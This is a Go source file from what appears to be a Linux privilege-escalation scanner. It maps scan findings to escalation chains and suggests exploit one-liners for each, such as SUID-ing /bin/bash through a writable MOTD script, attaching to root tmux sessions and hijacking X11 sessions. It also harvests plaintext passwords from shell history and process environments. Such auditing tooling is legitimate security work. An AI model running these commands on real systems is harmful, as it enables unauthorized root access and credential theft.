package core

import (
	"fmt"
	"path/filepath"
	"regexp"
	"sort"
	"strings"

	"talaria/models"
	"talaria/scanners"
)

// ── CHAIN 4: Writable authorized_keys + active SSH service ──────────────
type WritableSSHKeysChain struct{}

func (c *WritableSSHKeysChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, sshKey := range report.SSHKeys {
		if sshKey.IsDangerous && sshKey.Type == "authorized_keys" {
			for _, netConn := range report.NetworkConnections {
				if netConn.LocalPort == 22 && netConn.State == "LISTEN" {
					results = append(results, ChainResult{
						Name:       fmt.Sprintf("Writable authorized_keys for '%s' + SSH listening on :22", sshKey.TargetUser),
						RiskLevel:  "100% CONFIRMED",
						Exploit:    fmt.Sprintf("Append your public key to '%s' -> ssh %s@localhost", sshKey.Path, sshKey.TargetUser),
						TargetPath: sshKey.Path,
					})
				}
			}
		}
	}
	return results
}

// ── CHAIN 5: Writable .ssh directory + SSH service ──────────────
type WritableSSHDirChain struct{}

func (c *WritableSSHDirChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, sshKey := range report.SSHKeys {
		if sshKey.IsDangerous && sshKey.Type == ".ssh directory" {
			for _, netConn := range report.NetworkConnections {
				if netConn.LocalPort == 22 && netConn.State == "LISTEN" {
					results = append(results, ChainResult{
						Name:       fmt.Sprintf("Writable .ssh/ dir for '%s' + SSH on :22", sshKey.TargetUser),
						RiskLevel:  "100% CONFIRMED",
						Exploit:    fmt.Sprintf("Create '%s/authorized_keys' with your pubkey -> ssh %s@localhost", sshKey.Path, sshKey.TargetUser),
						TargetPath: sshKey.Path,
					})
				}
			}
		}
	}
	return results
}

// ── CHAIN 10: Session hijack (tmux/screen) to root (#4) ──────────────
type SessionHijackChain struct{}

func (c *SessionHijackChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, sh := range report.SessionHijack {
		if sh.IsDangerous && strings.Contains(sh.TargetUser, "root") {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Tmux/Screen session of root hijackable via '%s'", sh.Path),
				RiskLevel:   "100% CONFIRMED",
				Description: "Attach to the root tmux/screen session and execute commands with root privileges.",
				Exploit:     fmt.Sprintf("tmux -S %s attach || screen -x root/", sh.Path),
				TargetPath:  sh.Path,
			})
		}
	}
	return results
}

// ── CHAIN 19: PAM Policy / Script / Module Hijack → Root Code Execution ──────
type PAMRootChain struct{}

func (c *PAMRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, pam := range report.PAMResults {
		if !pam.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("PAM Vulnerability in '%s' (%s) → authentication bypass / root", pam.Path, pam.Type),
			RiskLevel:   pam.RiskLevel,
			Description: pam.Reason,
			Exploit:     pam.ExploitHint,
			TargetPath:  pam.Path,
		})
	}
	return results
}

// ── CHAIN 20: X11 Session Hijack → Desktop Takeover ───────────────────────
type XAuthoritySessionChain struct{}

func (c *XAuthoritySessionChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, x := range report.XAuthority {
		if !x.IsDangerous {
			continue
		}
		targetUser := x.TargetUser
		riskLevel := "LATERAL MOVEMENT CONFIRMED"
		if strings.Contains(targetUser, "root") || targetUser == "0" {
			riskLevel = "100% CONFIRMED"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("X11 Session Cookie readable for user '%s' (%s)", targetUser, x.Path),
			RiskLevel:   riskLevel,
			Description: fmt.Sprintf("Import .Xauthority cookie to capture keystrokes, take screenshots, or inject input into active X11 desktop session of %s.", targetUser),
			Exploit:     fmt.Sprintf("XAUTHORITY=%s xdotool key Super || xwd -root -out /tmp/screen.xwd", x.Path),
			TargetPath:  x.Path,
		})
	}
	return results
}

// ── CHAIN 29: Exposed Process Environment Tokens / Secrets ───────────────
type ProcEnvTokenChain struct{}

func (c *ProcEnvTokenChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, pe := range report.ProcEnvResults {
		if !pe.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Exposed environment secret in process '%s' (PID %d)", pe.ProcessName, pe.PID),
			RiskLevel:   pe.RiskLevel,
			Description: pe.Reason,
			Exploit:     pe.ExploitHint,
		})
	}
	return results
}

// ── CHAIN 38: Sudoers.d Drop-In Writability ─────────────────
type SudoersDropinChain struct{}

func (c *SudoersDropinChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, s := range report.SudoersDropin {
		risk := "100% CONFIRMED"
		if !s.IsDangerous {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Sudoers Drop-In Rule Injection: %s", filepath.Base(s.Path)),
			RiskLevel:   risk,
			Description: s.Reason,
			Exploit:     s.ExploitHint,
			TargetPath:  s.Path,
			TriggerType: "⚡ INSTANT",
			MitreID:     "T1548.003",
		})
	}
	return results
}

// ── CHAIN 39: Root Shell RC Poisoning ───────────────────────
type ShellRCPoisonChain struct{}

func (c *ShellRCPoisonChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, rc := range report.ShellRC {
		risk := "100% CONFIRMED"
		if rc.RiskLevel != "CRITICAL" {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Root Shell Initialization Poisoning: %s", filepath.Base(rc.Path)),
			RiskLevel:   risk,
			Description: rc.Reason,
			Exploit:     rc.ExploitHint,
			TargetPath:  rc.Path,
			TriggerType: "🔑 ON-LOGIN",
			MitreID:     "T1546.004",
		})
	}
	return results
}

// ── CHAIN 45: MOTD / Profile.d Login Execution ──────────────
type MotdProfiledChain struct{}

func (c *MotdProfiledChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, w := range report.Writeable {
		if strings.Contains(w.Type, "update-motd.d") {
			exploit := fmt.Sprintf("echo 'chmod +s /bin/bash' >> %s", w.Path)
			if strings.Contains(w.Type, "Directory") {
				exploit = fmt.Sprintf("echo -e '#!/bin/sh\\nchmod +s /bin/bash' > %s/99-pwn && chmod +x %s/99-pwn", w.Path, w.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Writable MOTD Script Execution on Login: %s", filepath.Base(w.Path)),
				RiskLevel:   "100% CONFIRMED",
				Description: fmt.Sprintf("Script '%s' executes with root privileges whenever an administrator logs in via SSH or console.", w.Path),
				Exploit:     exploit,
				TargetPath:  w.Path,
				TriggerType: "🔑 ON-LOGIN",
				MitreID:     "T1546.004",
			})
		} else if strings.Contains(w.Type, "profile.d") {
			exploit := fmt.Sprintf("echo 'echo \"[!] compromised\"' >> %s", w.Path)
			if strings.Contains(w.Type, "Directory") {
				exploit = fmt.Sprintf("echo -e '#!/bin/sh\\necho \"[!] compromised\"' > %s/99-pwn.sh && chmod +x %s/99-pwn.sh", w.Path, w.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Writable Profile.d Script Execution on Login: %s", filepath.Base(w.Path)),
				RiskLevel:   "POTENTIAL",
				Description: fmt.Sprintf("Script '%s' is sourced by all interactive login shells. Modifying this script executes code under the context of any logging-in user (including root).", w.Path),
				Exploit:     exploit,
				TargetPath:  w.Path,
				TriggerType: "🔑 ON-LOGIN",
				MitreID:     "T1546.004",
			})
		}
	}
	return results
}

// ── CHAIN 46: Active Sudo Token & TTY Injection Hijack ──────
type SudoTokenTTYChain struct{}

func (c *SudoTokenTTYChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, st := range report.SudoTokens {
		if !st.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Sudo Token / TTY Hijacking: %s", st.Vector),
			RiskLevel:   "100% CONFIRMED",
			Description: st.Reason,
			Exploit:     st.ExploitHint,
			TargetPath:  st.Path,
			TriggerType: "⚡ INSTANT",
			MitreID:     "T1548.003",
		})
	}
	return results
}

// ── CHAIN 35: Local Account Password Reuse (E3) ───────────────
type PasswordReuseChain struct{}

var (
	reAssignPwd  = regexp.MustCompile(`(?i)(?:password|pass|secret|token|key|pwd)\s*(?:=|:)\s*['"]?([^'"\s&|;<>]+)['"]?`)
	reCliFlagPwd = regexp.MustCompile(`(?i)(?:-p|--password|--pass)\s*['"]?([^'"\s&|;<>]+)['"]?`)
)

type candidateCred struct {
	Source, User, Password string
}

func collectSecretContentCandidates(secrets []models.SensitiveContentResult) []candidateCred {
	var candidates []candidateCred
	for _, sc := range secrets {
		snippetLower := strings.ToLower(sc.Snippet)
		if strings.Contains(snippetLower, "pass") || strings.Contains(snippetLower, "secret") || strings.Contains(snippetLower, "pwd") {
			parts := strings.SplitN(sc.Snippet, ":", 2)
			if len(parts) == 2 {
				val := strings.TrimSpace(parts[1])
				if len(val) >= 4 && len(val) <= 64 && !strings.Contains(val, " ") {
					candidates = append(candidates, candidateCred{
						Source:   sc.Path,
						User:     "",
						Password: val,
					})
				}
			}
		}
	}
	return candidates
}

func collectHistorySecretCandidates(history []models.HistorySecretResult) []candidateCred {
	var candidates []candidateCred
	for _, hs := range history {
		cmd := hs.Command
		if matches := reAssignPwd.FindStringSubmatch(cmd); len(matches) > 1 {
			pwd := strings.TrimSpace(matches[1])
			if len(pwd) >= 4 && len(pwd) <= 64 {
				candidates = append(candidates, candidateCred{
					Source:   hs.HistoryFile,
					User:     hs.User,
					Password: pwd,
				})
			}
		}
		if flagMatches := reCliFlagPwd.FindStringSubmatch(cmd); len(flagMatches) > 1 {
			pwd := strings.TrimSpace(flagMatches[1])
			if len(pwd) >= 4 && len(pwd) <= 64 {
				candidates = append(candidates, candidateCred{
					Source:   hs.HistoryFile,
					User:     hs.User,
					Password: pwd,
				})
			}
		}
	}
	return candidates
}

func collectProcEnvCandidates(procEnvs []models.ProcEnvResult) []candidateCred {
	var candidates []candidateCred
	for _, pe := range procEnvs {
		if pe.IsDangerous {
			keyUpper := strings.ToUpper(pe.Key)
			if strings.Contains(keyUpper, "PASS") || strings.Contains(keyUpper, "SECRET") || strings.Contains(keyUpper, "PWD") {
				val := strings.TrimSpace(pe.ValueSample)
				if len(val) >= 4 && len(val) <= 64 {
					candidates = append(candidates, candidateCred{
						Source:   fmt.Sprintf("/proc/%d/environ (%s)", pe.PID, pe.ProcessName),
						User:     "",
						Password: val,
					})
				}
			}
		}
	}
	return candidates
}

func collectCandidateCredentials(report *models.ScanReport) []candidateCred {
	var candidates []candidateCred
	if len(report.SecretContent) > 0 {
		candidates = append(candidates, collectSecretContentCandidates(report.SecretContent)...)
	}
	if len(report.HistorySecrets) > 0 {
		candidates = append(candidates, collectHistorySecretCandidates(report.HistorySecrets)...)
	}
	if len(report.ProcEnvResults) > 0 {
		candidates = append(candidates, collectProcEnvCandidates(report.ProcEnvResults)...)
	}
	return candidates
}

func collectPasswordReuseTargetUsers(targetUser string) []string {
	prioritized := []string{"root"}
	if targetUser != "" && targetUser != "root" && targetUser != "nobody" {
		prioritized = append(prioritized, targetUser)
	}

	otherMap := make(map[string]bool)
	for _, u := range scanners.CachedSystemUsers() {
		if u.Username != "" && u.Username != "nobody" && u.Username != "root" && u.Username != targetUser {
			otherMap[u.Username] = true
		}
	}

	otherUsers := make([]string, 0, len(otherMap))
	for u := range otherMap {
		otherUsers = append(otherUsers, u)
	}
	sort.Strings(otherUsers)
	return append(prioritized, otherUsers...)
}

func buildPasswordReuseChainResult(targetUser, source string) ChainResult {
	return ChainResult{
		Name:        fmt.Sprintf("Potential Credential Reuse: %s credential found in %s", targetUser, source),
		RiskLevel:   "POTENTIAL - PASSWORD REUSE",
		Description: fmt.Sprintf("A plaintext credential was identified in '%s'. Account '%s' may share this password across local authentication services.", source, targetUser),
		Exploit:     fmt.Sprintf("Verify offline or test manually: su - %s", targetUser),
		TargetPath:  source,
	}
}

func crossReferenceCandidates(candidates []candidateCred, userList []string) []ChainResult {
	var results []ChainResult
	seen := make(map[string]bool)
	for _, cand := range candidates {
		for _, targetUser := range userList {
			if targetUser == cand.User {
				continue
			}

			key := targetUser + "|" + cand.Password
			if seen[key] {
				continue
			}
			seen[key] = true

			// E3 constraint: Report as POTENTIAL only, never active PAM calls
			results = append(results, buildPasswordReuseChainResult(targetUser, cand.Source))
			if len(results) >= 5 {
				return results
			}
		}
	}
	return results
}

func (c *PasswordReuseChain) Evaluate(report *models.ScanReport) []ChainResult {
	candidates := collectCandidateCredentials(report)
	if len(candidates) == 0 {
		return nil
	}
	userList := collectPasswordReuseTargetUsers(report.TargetUser)
	return crossReferenceCandidates(candidates, userList)
}
